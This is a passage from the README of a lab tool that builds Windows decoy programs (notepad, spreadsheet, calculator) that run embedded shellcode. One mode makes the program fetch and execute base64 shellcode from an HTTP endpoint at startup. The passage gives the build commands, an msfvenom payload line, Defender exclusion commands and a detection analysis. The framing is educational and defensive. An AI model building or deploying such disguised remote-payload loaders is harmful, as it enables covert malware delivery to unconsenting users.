So `python3 build_loader.py` on the command line alone is not enough to build: without arguments the window opens instead. `python3 build_loader.py --skin sheet` builds `Kalkylark.exe` in the current folder.

### Input Validation

Four layers check the input, each with its own error. They check only what the builder needs: `endpoint.txt` and the endpoint itself are read when the built program starts, not at build time (see [What the endpoint program does when it starts](#what-the-endpoint-program-does-when-it-starts)):

| Layer | What it checks | Example |
| --- | --- | --- |
| argparse | The form of the command line: an argument must be known, and `--skin` must be one of its choices | `--skin installer` is refused: `invalid choice: 'installer' (choose from 'notes', 'sheet', 'calc')` |
| `main()` and `endpoint_url()`, before anything is compiled | `--endpoint` cannot be combined with `--payload` or `--reference`. The address must start with `http://` or `https://` and have a host; the port must be a number; at most 2048 characters, ASCII only, no whitespace, quotation marks or backslashes. Nothing is fetched | `--endpoint ftp://localhost/payload` is refused with `Endpointen måste vara en http://- eller https://-adress med en värd: ftp://localhost/payload` |
| `build()`, before anything is compiled | The file name: it must end in `.exe`, match `^[A-Za-z0-9][A-Za-z0-9 _-]{0,39}$` and not be a reserved Windows device name such as `CON` or `NUL`. A payload file or icon file that is named must exist, a payload file must not be empty, and `--reference` cannot be combined with a payload. The compiler must be found | `con.exe` is refused with a message about the file name |
| The compiler | The C file and the resource file | A broken `.ico` file makes `windres` fail; the last lines of its output are shown |

The code of the third layer:

```python
    if skin not in SKINS:
        raise BuildError(f"Okänt skal: {skin}. Välj bland: {', '.join(SKINS)}.")
    stem = output.stem
    if output.suffix.lower() != ".exe" or not NAME_PATTERN.fullmatch(stem) or stem.lower() in RESERVED_NAMES:
        raise BuildError("Filnamnet måste sluta med .exe och får innehålla bokstäver, siffror, "
                         "mellanslag, - och _. Det får inte vara ett reserverat namn som CON eller NUL.")
```

The name is checked before the compiler starts, so a bad name never creates a file.

### Error Handling

The errors a user can fix are a `BuildError`. `main()` catches it, prints the message with `[FAIL ]` in front (`[FEL  ]` in Swedish) and without a traceback, and returns exit code 2:

```python
    try:
        if args.endpoint and args.payload:
            raise BuildError("Välj antingen --payload eller --endpoint.")
        if args.endpoint and args.reference:
            raise BuildError(REFERENCE_WITH_PAYLOAD)
        endpoint = endpoint_url(args.endpoint) if args.endpoint else None
        if endpoint:
            report("info", f"{texts['endpoint_info']} {endpoint}", language)
        default = DEFAULT_NAMES[args.skin]
        if args.reference:
            default = f"{Path(default).stem}-reference.exe"
        output = Path(args.out or default)
        report("info", f"{texts['building']} {output}", language)
        build(args.skin, output, Path(args.payload) if args.payload else None,
              Path(args.icon) if args.icon else None, reference=args.reference, endpoint=endpoint)
    except BuildError as error:
        report_failure(error, language)
        return 2
    report_built(output, language)
    return 0
```

What the user sees, for commands that cannot build. The banner is printed on standard output before the message:

| Command | Output on standard error |
| --- | --- |
| `python3 build_loader.py --skin installer --out x.exe` | The usage lines, then `build_loader.py: error: argument --skin: invalid choice: 'installer' (choose from 'notes', 'sheet', 'calc')` |
| `python3 build_loader.py --lang de --help` | The usage lines, then `build_loader.py: error: argument --lang: invalid choice: 'de' (choose from 'en', 'sv')` |
| `python3 build_loader.py --out x.txt` | `[FAIL ] Filnamnet måste sluta med .exe och får innehålla bokstäver, siffror, mellanslag, - och _. Det får inte vara ett reserverat namn som CON eller NUL.` |
| `python3 build_loader.py --skin sheet --out con.exe` | The same message about the file name |
| `python3 build_loader.py --lang sv --out x.txt` | `[FEL  ] Filnamnet måste sluta med .exe och får innehålla bokstäver, siffror, mellanslag, - och _. Det får inte vara ett reserverat namn som CON eller NUL.` |
| `python3 build_loader.py --skin notes --icon finns-inte.ico --out x.exe` | `[FAIL ] Ikonfilen finns inte: finns-inte.ico` |
| `python3 build_loader.py --skin notes --payload finns-inte.bin --out x.exe` | `[FAIL ] Lastfilen finns inte: finns-inte.bin` |
| With an empty `tom.bin`: `python3 build_loader.py --skin notes --payload tom.bin --out x.exe` | `[FAIL ] Lastfilen är tom.` |
| `python3 build_loader.py --skin notes --payload egen.bin --reference --out x.exe` | `[FAIL ] En referensversion har ingen last. Välj antingen --reference, --payload eller --endpoint.` |
| `python3 build_loader.py --skin notes --payload egen.bin --endpoint http://localhost:8000/payload --out x.exe` | `[FAIL ] Välj antingen --payload eller --endpoint.` |
| `python3 build_loader.py --skin notes --endpoint http://localhost:8000/payload --reference --out x.exe` | `[FAIL ] En referensversion har ingen last. Välj antingen --reference, --payload eller --endpoint.` |
| `python3 build_loader.py --skin notes --endpoint ftp://localhost/payload --out x.exe` | `[FAIL ] Endpointen måste vara en http://- eller https://-adress med en värd: ftp://localhost/payload` |
| `python3 build_loader.py --skin notes --endpoint http://127.0.0.1:abc/payload --out x.exe` | `[FAIL ] Endpointens port är felaktig: http://127.0.0.1:abc/payload` |
| `python3 build_loader.py --skin notes --endpoint http://:8000/payload --out x.exe` | `[FAIL ] Endpointen måste vara en http://- eller https://-adress med en värd: http://:8000/payload` |
| `python3 build_loader.py --skin notes --endpoint "http://127.0.0.1:8000/a b" --out x.exe` | `[FAIL ] Endpointens adress får vara högst 2048 tecken, bara ASCII och inga blanksteg, citattecken eller omvända snedstreck.` |

An endpoint that cannot be reached, answers with another status than 200, or answers without JSON and the field `payload`, is no error of the builder: the built program then runs the demo payload in the file. See the next section.

In the window, the same message is shown in a dialog box. Every error ends with exit code 2 and builds nothing. The build itself runs in a temporary folder that is removed afterwards, also when it fails.

### What the endpoint program does when it starts

A program built with `--endpoint` holds the fallback address and the demo payload. Its security boundary is different from the other programs: it contacts a remote endpoint and runs what the endpoint answers, every time it starts, and the address comes from a file. What is still not built: a command channel, remote access to the computer, anything that sends data from the computer. The request carries the User-Agent only. The window opens first, as always. The payload thread begins by reading `endpoint.txt` in the program's own folder: one line with an `http://` or `https://` address of ASCII characters, at most 2047 characters. A byte order mark, and spaces and line breaks around the address, are allowed. A missing file, or any other content, makes the program use the address from the build, `http://127.0.0.1:8000/payload` in the package. Then the thread sends one GET to the address with Windows' own WinHTTP and the User-Agent `NorthDetect Loader/0.2.0`, through the machine's WinHTTP proxy settings. The timeouts are 5 seconds for the name, 5 for the connection, 10 for the request and 10 for the answer. At most 16 MiB is read. The answer must have status 200 and be JSON; the program takes the first key named `payload` on any level, as base64, for at least one byte, and runs the bytes through the same five memory steps as the demo payload. When anything fails (no answer, another status, no JSON, no field, not base64, empty), the program runs the demo payload in the file instead and says nothing about it. `https` with a certificate the machine does not trust fails too, and there is no option that ignores certificate errors, on purpose. A wrong address in `endpoint.txt` looks exactly like no endpoint. The only sign of a reached endpoint is the line it logs itself, `[INFO ] <address> GET /payload 200`. When the address points at a machine that does not answer, the fallback comes after the timeouts; when nothing listens on the address, the connection is refused at once.

### Help Menu

The help menu is written by argparse from the `help` texts in `TEXT`. This is the actual output of `python3 build_loader.py --help`:

```text
usage: build_loader.py [-h] [--skin {notes,sheet,calc}] [--out OUT]
                       [--payload PAYLOAD] [--endpoint ENDPOINT] [--icon ICON]
                       [--reference] [--lang {en,sv}] [--version]

       N
       |
   \   |   /       N  O  R  T  H  D  E  T  E  C  T
    \  |  /
     \ | /         #      ###   ###  ####  ##### ####
   ---\|/---       #     #   # #   # #   # #     #   #
       o           #     #   # ##### #   # ####  ####
   ---/|\---       #     #   # #   # #   # #     #  #
     / | \         #####  ###  #   # ####  ##### #   #
    /  |  \
   /   |   \       Windows loader - isolated lab only
       |
       S           v0.2.0 | (c) 2026 Jennie Söderlund Lärkfors

NorthDetect Loader is a loader for education, security research and lab
testing with written permission. It builds a harmless demonstration program
with a working window: a notepad, a spreadsheet or a calculator. The demo
payload opens Calculator and nothing else. In an isolated lab, --payload gives
a payload of your own, and --endpoint makes the program fetch one from a REST
endpoint that answers with JSON, when it starts; without an answer the demo
payload runs.

options:
  -h, --help            show this help message and exit
  --skin {notes,sheet,calc}
                        which program the window looks like (default: notes)
  --out OUT             path of the program to build (default: the program's
                        name in the current folder)
  --payload PAYLOAD     raw shellcode in a .bin file, for an isolated lab
                        only. Without it the demo payload is used
  --endpoint ENDPOINT   a REST endpoint (http:// or https://) that answers
                        with JSON, {"payload": "<shellcode in base64>"}. The
                        built program fetches the payload from it when it
                        starts, with Windows' own WinHTTP, for an isolated lab
                        only. The program reads endpoint.txt next to itself
                        first, and uses this address when that file is missing
                        or holds no valid address. When no endpoint answers,
                        the demo payload in the file runs instead
  --icon ICON           .ico file as the program's icon
  --reference           build the reference version: the same window, without
                        payload and shellcode
  --lang {en,sv}        language of the help menu and the messages (default:
                        en)
  --version             show program's version number and exit

examples:
  python build_loader.py --skin notes --out dist/Anteckningar.exe   # the notepad
  python build_loader.py --skin sheet --reference --out dist/Kalkylark-reference.exe
  python build_loader.py --skin calc --reference --out dist/Kalkylator-reference.exe   # the calculator
  python build_loader.py --payload egen.bin --out dist/Egen.exe   # lab only: a payload of your own
  python build_loader.py --endpoint http://localhost:8000/payload --out Egen.exe   # endpoint.txt next to the program is read first
  python build_loader.py                                          # the window
```

`python3 build_loader.py --lang sv --help` gives the same menu in Swedish: the tagline of the banner, the two sentences, the texts of the arguments and `exempel:`. The usage line, `options:`, and the texts of `-h, --help` and `--version` come from argparse and are English in both languages. In a terminal the banner is coloured: the compass rose dark green, LOADER and the version turquoise, NORTHDETECT white, the tagline grey-blue. Without a terminal, or with `NO_COLOR` set, there is no colour code. In a terminal narrower than 72 characters the banner becomes one line, `NorthDetect Loader v0.2.0 | isolated lab only`.

## Verified Benign Usage Examples

These examples build and start only what this project contains: the reference programs without any payload, the demonstration programs with the demo payload that opens Calculator, and the endpoint program, which is built in example 4 and is the only program in the release. It has not been seen working on Windows. Every command was run on Linux on 2026-12-15. The owner started the demonstration programs once on a Windows machine on 2026-12-15: both opened Calculator, see [Testing](#testing). A payload of your own does not belong in these examples. It belongs in the isolated lab only, under the rules in the [user guide](docs/user-guide.md).

### 1. Build the reference programs: the windows without payload

```bash
python3 make_release.py --reference
```

Output: the banner, then `[ OK  ] Built dist/northdetect-loader-0.2.0-reference-win64.zip` with the file's size and SHA-256. The ZIP holds `Anteckningar-reference.exe`, `Kalkylark-reference.exe`, `Kalkylator-reference.exe`, `ui_probe.exe`, a `Readme.txt` and `SHA256SUMS`. It contains no shellcode, so it needs no exclusion in Defender. On a Windows machine, the interface test checks a reference program:

```text
ui_probe.exe Anteckningar-reference.exe notes
ui_probe.exe Kalkylark-reference.exe sheet
ui_probe.exe Kalkylator-reference.exe calc
```

Every line that starts with `PASS` is a check that held. The last line gives the numbers.

### 2. Build the demonstration program

```bash
python3 build_loader.py --skin notes --out dist/Anteckningar.exe
```

Output: the banner, then `[INFO ] Building dist/Anteckningar.exe` and `[ OK  ] Built dist/Anteckningar.exe` with the file's size and SHA-256. The demonstration programs are not in the release: the package is made in example 4.

### 3. Run it in an isolated Windows lab

1. **Start with the reference version.** It contains no payload, so the interface can be looked at and tested without any exclusion in Defender (example 1).
2. **Copy the file, the package or the folder `windows`** into an isolated Windows virtual machine that has no shared folders and no access to anything you cannot afford to lose. `Kalkylator.exe` needs nothing. To see the payload come from an endpoint, the reference endpoint runs on the same machine (the machine needs Python 3 for it), or on another machine in the lab with its address in `endpoint.txt`.
3. **Add the lab folder to Defender's exclusions**, or Defender removes the file. In PowerShell as administrator:
   ```powershell
   Add-MpPreference -ExclusionPath C:\labb
   ```
4. **Start the file.** Expected result: the window opens, Calculator starts, and the window stays until you close it. For `Kalkylator.exe` this is **not verified**: the owner opened the earlier build, which had no fallback, twice on 2026-12-15; the window opened and no Calculator. The expected result: the calculator window and Windows' Calculator, and with the endpoint running its line in the endpoint's window.
5. **Remove the exclusion when you are done**, and delete the files:
   ```powershell
   Remove-MpPreference -ExclusionPath C:\labb
   ```

The complete guide with analysis steps, the Windows test checklist, expected observations and cleanup: [docs/user-guide.md](docs/user-guide.md).

### 4. Build the endpoint program

The reference endpoint serves the demo payload as JSON. Start it, and build a program that fetches its payload from it. Both commands were run on Linux on 2026-12-15:

```bash
python3 endpoint_server.py --port 8765 &
python3 build_loader.py --skin calc --endpoint http://127.0.0.1:8765/payload --out dist/Kalkylator.exe
```

Output of the second command: the banner, then `[INFO ] Fallback endpoint, used by the program when endpoint.txt next to it is missing or invalid: http://127.0.0.1:8765/payload`, then `[INFO ] Building dist/Kalkylator.exe` and `[ OK  ] Built dist/Kalkylator.exe` with the file's size and SHA-256. Nothing is asked of the endpoint at build time. The file `Kalkylator.exe` holds the address as a UTF-16 string, `WINHTTP.dll` in its import table, and the demo payload once, as the fallback.

`python3 make_release.py` makes the package `dist/northdetect-loader-0.2.0-win64.zip`: `[INFO ] Building Kalkylator.exe`, then `[ OK  ] Built` with the file's size and SHA-256. The package holds that program, `endpoint.txt`, a `Readme.txt` and `SHA256SUMS`. The same four files are in the folder `windows` of the repository and in the package on the release page.

**The address: `endpoint.txt`.** The program reads this file in its own folder at every start. As shipped it holds one line, `http://127.0.0.1:8000/payload`. For an endpoint on another machine, start the endpoint there on that machine's address, and change the line:

```bash
python3 endpoint_server.py --host 10.0.0.5
```

```text
http://10.0.0.5:8000/payload
```

No new build is needed. The line must be one `http://` or `https://` address of ASCII characters, at most 2047 characters. Without the file, or with any other content, the program uses the address from the build. The command with `--host` was not run: only `127.0.0.1` was tested.

**When the program starts: not verified.** This is what the source code does, not something that was seen. `Kalkylator.exe` opens its calculator window. Its payload thread reads `endpoint.txt`; without the file it asks `http://127.0.0.1:8765/payload`. The endpoint answers with the demo payload in JSON and logs `[INFO ] 127.0.0.1 GET /payload 200`: that is the line to look for in the lab. The program runs the bytes through the same five memory steps as the demo payload. When the endpoint is not running, the thread runs the demo payload in the file instead, and Windows' Calculator opens all the same. In the owner's two runs of the earlier build, without fallback, on 2026-12-15 the window opened and no Calculator; the second time the endpoint was not running, and the cause of the first is not established. An endpoint of your own is a payload of your own: the lab rules of the [user guide](docs/user-guide.md) apply.

## Testing

Run from the project folder:

```bash
python3 -m pytest -q
```

| Check | Linux (2026-12-15) | Windows |
| --- | --- | --- |
| Automated tests | 76 passed, 3 skipped | 69 passed on a GitHub Windows runner; the tests with payload not run |
| Tests without payload on a GitHub Windows runner (workflow "Windows reference tests") | Not applicable | **69 passed, 10 deselected** on 2026-12-16, in run [49767184399](https://github.com/jennie-cyber/northdetect-loader/actions/runs/49767184399), the second run of that day: the first was cancelled. Ten runs the day before. The workflow starts only by hand |
| The programs build for the three skins and are window programs (GUI subsystem) with the demo payload, their version information, their default icon and the manifest | Passed | Not run |
| A program built without `--payload` holds the demo payload, 296 bytes plus the closing zero, exactly once | Passed | Not run |
| A custom payload is embedded byte for byte | Passed | Not run: the test has the marker `payload` |
| An endpoint program builds: the address in UTF-16LE, the file name `endpoint.txt`, `WINHTTP.dll` and the file functions imported, no `WriteFile`, the demo payload exactly once as the fallback, the five steps present | Passed | Passed on a GitHub Windows runner |
| The line of `endpoint.txt`: 14 answers in plain C, read by `decode_probe endpoint` | Passed, with the machine's own C compiler | Passed on a GitHub Windows runner |
| The calculator skin holds its keys, its display and its messages | Passed | Passed on a GitHub Windows runner |
| The calculator: twenty keys by their label, `7 + 8 = 15`, `9 × 6 = 54`, `5 ÷ 0` gives a message, `1,5 − 1 = 0,5`, backspace, the status bar's expression, and the same keys typed on the keyboard (`ui_probe.exe calc`) | Skipped: Windows programs | **Passed** on a GitHub Windows runner: 30 checks, 0 failed, at 96 DPI |
| The JSON field `payload` and base64 are read in plain C: 19 answers and a 300-byte payload (20 tests) | Passed, with the machine's own C compiler | Passed on a GitHub Windows runner, with the runner's MinGW |
| Seven bad addresses and two forbidden combinations are refused | Passed | Not run |
| The endpoint program: `endpoint.txt` read, one GET with WinHTTP when it starts, the answer run, or the demo payload when nothing is fetched | Not possible: Linux has no way to run it | **Not seen running.** The owner opened the earlier build, without fallback, twice on 2026-12-15: the window opened and no Calculator; the second time the endpoint was not running |
| The manifest names the program and turns on the Windows theme | Passed | Passed on a GitHub Windows runner |
| Reference programs contain no shellcode and no memory or thread function of the loader | Passed | Passed on a GitHub Windows runner |
| A custom icon is embedded as a resource | Passed | Not run |
| The reference endpoint answers with JSON: the demo payload in base64 at `/payload`, the number of bytes at `/`, status 404 elsewhere, every request logged | Passed | Passed on a GitHub Windows runner |
| Compiler warnings for every skin, for the endpoint program and for the interface test (`-Wall -Wextra`) | None | Not run |
| Invalid input (unknown skin, bad or reserved file names, a missing payload or icon file, an empty payload, reference combined with payload) is refused with a clear message | Passed | Passed on a GitHub Windows runner |
| Both release ZIPs hold their files and `Readme.txt`, and every value in `SHA256SUMS` matches | Passed | Both packages: passed on a GitHub Windows runner |
| The four files in `windows/` are the ones of the package `northdetect-loader-0.2.0-win64.zip`: byte for byte, and every value in `SHA256SUMS` matches | Passed | Same files |
| Build from a clean, unpacked copy of the project | Passed | Passed: the runner's checkout of the source |
| Builder's window opens with all its fields | Passed, on a virtual display | Not run |
| Banner, colours and help menu: the approved art, one line in a narrow terminal, colour codes only in a terminal, both help menus | Passed | Passed on a GitHub Windows runner; the colours themselves not seen |
| Machine code unchanged by the simplification of version 0.2.0: every section of the four programs equal to a build of the source of the original school project | Passed | Same source |
| Interface of the reference programs: title, menus, shortcuts, status bar, icon, layout, scale (`ui_probe.exe`) | Skipped: Windows programs | **Passed** on a GitHub Windows runner: 24, 21 and 30 checks, 0 failed, at 96 DPI |
| Running the demonstration programs | Not possible | **Started by the owner on a Windows machine on 2026-12-15:** both open Calculator. Nothing else was reported. The builder still makes them; the release does not hold them |
| Payload and payload thread compared with version 0.1.0 | Unchanged | Same source |

Commands, environment and full results: [docs/test-results.md](docs/test-results.md). Every check with its result for both systems: [docs/test-matrix.md](docs/test-matrix.md).

## Security Considerations

### The tool runs the payload it is built with

The builder embeds the demo payload of `src/payload_demo.h`, or the bytes of a payload file given with `--payload`. It does not check what a payload does. A program built without `--payload` holds the demo payload exactly once: a test checks that for the three skins. A program built with `--payload` holds exactly the bytes of that file. A program built with `--endpoint` holds the demo payload and asks the endpoint first: it runs whatever the endpoint answers, every time it starts, and the demo payload when nothing is answered. The address comes from `endpoint.txt` next to the program. The builder itself makes no network traffic. The built program opens no connection, whatever way its payload was given, except the endpoint program: it reads one file, `endpoint.txt`, and opens one connection when it starts. Build only with payloads you generated yourself and understand, and only in the isolated lab. The technique is the technique of a loader, and the next sections say what that means.

### Static analysis and dynamic analysis

**Static analysis** looks at the file without running it. In a built program without `--endpoint` it finds:

- the payload as plain bytes. The string `C:\Windows\System32\calc.exe` is readable in the file;
- an import table with `VirtualAlloc`, `VirtualProtect` and `CreateThread` next to window functions;
- a PE32+ header with GUI subsystem, an application manifest that turns on the Windows theme, and no digital signature;
- version information that names the decoy, not the loader.

A reference program shows the same picture without the first two points: no payload bytes, and no memory or thread function among the imports of the program's own code.

The endpoint program shows the first point as the others do, because it holds the demo payload once, and adds the address and the file name `endpoint.txt` as UTF-16 strings, `WINHTTP.dll`, and the file functions `CreateFileW` and `ReadFile` in the import table. All are new indicators for that program. It still has the second point, and a network connection to the endpoint when it starts. Which name Defender gives it is not known: the file was never scanned, and the same detection as for the demonstration programs is expected.

**Dynamic analysis** looks at the program while it runs. In a program without `--endpoint` it would see:

- a thread whose start address lies in private memory that the program allocated itself, not in the program or in any DLL;
- a new process, `calc.exe`, started by a program that has no reason to start other programs;
- memory that is switched from read-and-write to read-and-execute.

The first list is enough for a signature scan. The second list is what behaviour-based detection and an analyst with logs use. None of the dynamic points has been tested with monitoring tools in this lab; they follow from the source code. For the endpoint program the second list has one more point: one connection to the endpoint when the program starts.

### How antivirus detects a loader

| Method | What it compares | What it finds in this program |
| --- | --- | --- |
| Signature-based | Bytes and strings of the file with known patterns | The Metasploit shellcode, stored unencrypted. Defender reports `Trojan:Win64/Meterpreter.E`. The endpoint program holds the same shellcode, and also `WINHTTP.dll` and the address as a UTF-16 string |
| Heuristic | Rules about the file: packers, unusual sections, imports that rarely occur together | Executable memory next to a graphical program, unsigned file. For the endpoint program also `WINHTTP.dll` next to window functions. Not tested |
| Behaviour-based | What the process does: memory that becomes executable, threads outside modules, child processes | Exactly what the payload thread does. For the endpoint program also one connection when it starts. Not tested: no EDR was used in the lab |

A detection here is not a mistake by the antivirus. The file really contains shellcode from Metasploit, and the program really uses the technique that malicious loaders use. The demo payload being harmless is something the scanner cannot know.

Full analysis with commands and observations: [docs/detection-analysis.md](docs/detection-analysis.md).

### Microsoft Defender: observed and not verified

The observations were made on 2026-12-06 and 2026-12-08 in the lab's Windows virtual machine, with Defender active and real-time protection on.

| Statement | Status |
| --- | --- |
| An on-demand Defender scan of the simple console loader (`loader.exe`, same demo payload apart from four bytes) reports `Trojan:Win64/Meterpreter.E` | Observed |
| That console loader, started from a folder excluded in Defender, opened Calculator | Observed |
| A copy of it written to `%TEMP%` after the exclusion was removed was not blocked at write time; a later scan found the threat. The reason was not established | Observed, reason unknown |
| Defender reacted when the release ZIP of version 0.1.0 was downloaded from GitHub; the threat name shown was not noted down | Observed by the user, details missing |
| On the release ZIP and the three programs of version 0.1.0, Defender reported `Trojan:Win64/Meterpreter.E` and `HackTool:Win32/PowerSploit.A`. Which file gave which detection was not noted | Observed by the user on 2026-12-08 |
| Defender reports the same name for the programs of version 0.2.0 | **Not verified.** They contain the same payload bytes, so the same detection is expected |
| Defender reports the same name for `Kalkylator.exe` | **Not verified.** It holds the same payload bytes, so the same detection is expected; the file was never scanned |
| Defender leaves the reference programs alone | **Not verified.** They contain no shellcode |
| What happens when a program runs without a Defender exclusion | Not verified |
| Behaviour-based detection, for example with an EDR | Not verified |
| Other antivirus engines | Not verified |

### Harmless demo payload versus risky technique

The demo payload is generated with Metasploit:

```bash
msfvenom -p windows/x64/exec CMD='C:\Windows\System32\calc.exe' EXITFUNC=thread -f raw
```

It is 296 bytes. It resolves three functions from `kernel32.dll` (`WinExec`, `GetVersion`, `ExitThread`) and one from `ntdll.dll` (`RtlExitUserThread`), starts Calculator and ends its own thread. It does not touch files, does not open a connection and collects nothing. See [the technical note](docs/architecture.md#the-demo-payload).

**The demo payload is harmless. The technique is not.** A loader runs whatever shellcode it is built with, and it hides that it does so behind a normal-looking window. For the endpoint program it means: whatever its endpoint answers when it starts, or else the demo payload. With another payload, the same program could encrypt files, record keystrokes or open a door to an attacker. Three things follow:

1. Treat every loader as dangerous, whatever its author says about it, and judge it by what a security product and an analysis show.
2. Build only with payloads you generated yourself and understand. NorthDetect Loader does not check what a payload does, and an endpoint program runs whatever its endpoint answers, every time it starts.
3. Do not use the tool to make someone run code they did not agree to. That is a crime even when the payload is harmless.

### Verifying files with SHA-256

A SHA-256 value is a fingerprint of a file's bytes. If one byte changes, the value changes. Every release ZIP and the folder `windows` hold a `SHA256SUMS` file with one value per file: the program and `endpoint.txt` as shipped. After you change `endpoint.txt`, its line no longer matches; that is expected. Compare before you run anything:

```bash
# Linux
sha256sum -c SHA256SUMS
```

```powershell
# Windows (PowerShell)
Get-ChildItem C:\labb\*.exe | Get-FileHash -Algorithm SHA256 | Format-Table Hash, Path
```

Each value must match the line with the same file name in `SHA256SUMS`. A mismatch means the file is not the one that was built: it was damaged, changed or replaced. A package of the release also gets a SHA-256 value, shown by GitHub on the release page, so it can be checked before it is unpacked. The ZIP under **Code** is made anew at every download and has no fixed value.

The project's own tests recompute every value of both packages and compare it with `SHA256SUMS`.

## Limitations

- Antivirus detects the demo payload. The tool shows how a loader looks to a user; it is not made to avoid detection.
- The release holds one program only, the endpoint program. The two demonstration programs with the demo payload are still made by the builder, but they are not in the package, the folder `windows` or the release.
- The demonstration programs, which the builder still makes, have run on Windows once: the owner started both on 2026-12-15, and both opened Calculator. The window after the start was not written down for them. The reference programs, which have the same windows, passed the interface test on a GitHub Windows runner (Windows Server 2025, 96 DPI): the window, the menu commands, the shortcuts, the status bar, the icon and the layout work there. The look on a real screen and other display scales are not seen.
- The workflow for GitHub Actions ran ten times on 2026-12-15 and twice on 2026-12-16; the last run passed every step. The second workflow, `windows-endpoint.yml`, is prepared and has not run: it waits for the owner's explicit decision, since the fallback would run the demo payload on the runner if the fetch failed. The workflow starts only by hand and cannot check everything: a session without an interactive desktop skips the keyboard checks of the interface test, and the display scale and the look of the windows need a person at a Windows machine.
- The calculator's look on a real screen, and at other display scales than 96 DPI, was not seen. Its window, keys and sums passed the interface test on a GitHub Windows runner.
- The builder's window, its dialogs and the error messages are in Swedish, and so are the built windows (menu names, titles, column headers, sample rows). The command line is English by default and Swedish with `--lang sv`.
- The colours of the banner were checked in a terminal on Linux only. Windows Terminal, PowerShell and cmd have not been seen.
- The spreadsheet shows a table with sample rows. It does not calculate.
- The decoy imitates types of programs, not a document file such as an Excel sheet, and it does not open or save files.
- The payload runs once, at start. A custom payload must end its own thread, or the window closes as soon as the payload is done.
- The builder does not inspect a payload. Any file given with `--payload` is embedded in the program, and the endpoint program runs any bytes the endpoint returns in the JSON field `payload`.
- `--endpoint` exists on the command line only. The builder's window has no field for it.
- `Kalkylator.exe` has not been seen running, neither with an endpoint answering nor without one; the fallback follows from the source code. The owner opened the earlier build, without fallback, on a Windows machine on 2026-12-15: the window opened and no Calculator. The second time the endpoint was not running; the cause of the first time is not established. Linux has no way to run it.
- The endpoint program's address stands in a plain text file next to it. Whoever can write in that folder can point the program at another endpoint, and the program does not check what the endpoint answers. The fallback address from the build is visible in the file as a UTF-16 string.
- A failed fetch is silent: a wrong address in `endpoint.txt` looks exactly like no endpoint, and in both cases the demo payload runs. The only sign of a fetched payload is the line in the endpoint's own window. When the address points at a machine that does not answer, Calculator comes after the timeouts.
- The endpoint program contacts a remote endpoint and runs what the endpoint answers, every time it starts. It still has no command channel, no remote access to the computer, and it sends no data from the computer: the request carries the User-Agent only.
- The endpoint program opens one connection when it starts, to the endpoint. Programs built without `--endpoint` open none.
- The window class is named `DecoyLoaderWindow`, and **Hjälp → Om** names the tool. Both are easy to find for anyone who looks.
- Building on Windows and macOS is untested.
- No licence has been chosen.

## Licensing

No licence has been chosen yet. Until one is, the default of copyright law applies: all rights reserved. Do not redistribute the source or the built programs without written permission from the owner.

Responsible use means:

- only your own systems, or systems whose owner has given you written permission;
- an isolated lab, never a school's, an employer's or another person's real environment;
- no attempt to get the program past antivirus or another security control;
- no sending of the program to anyone who has not agreed to run it.

In Sweden, unauthorized access to a computer is the crime of dataintrång (Brottsbalken 4 kap. 9 c §), also when the purpose is to learn. See [SECURITY.md](SECURITY.md).
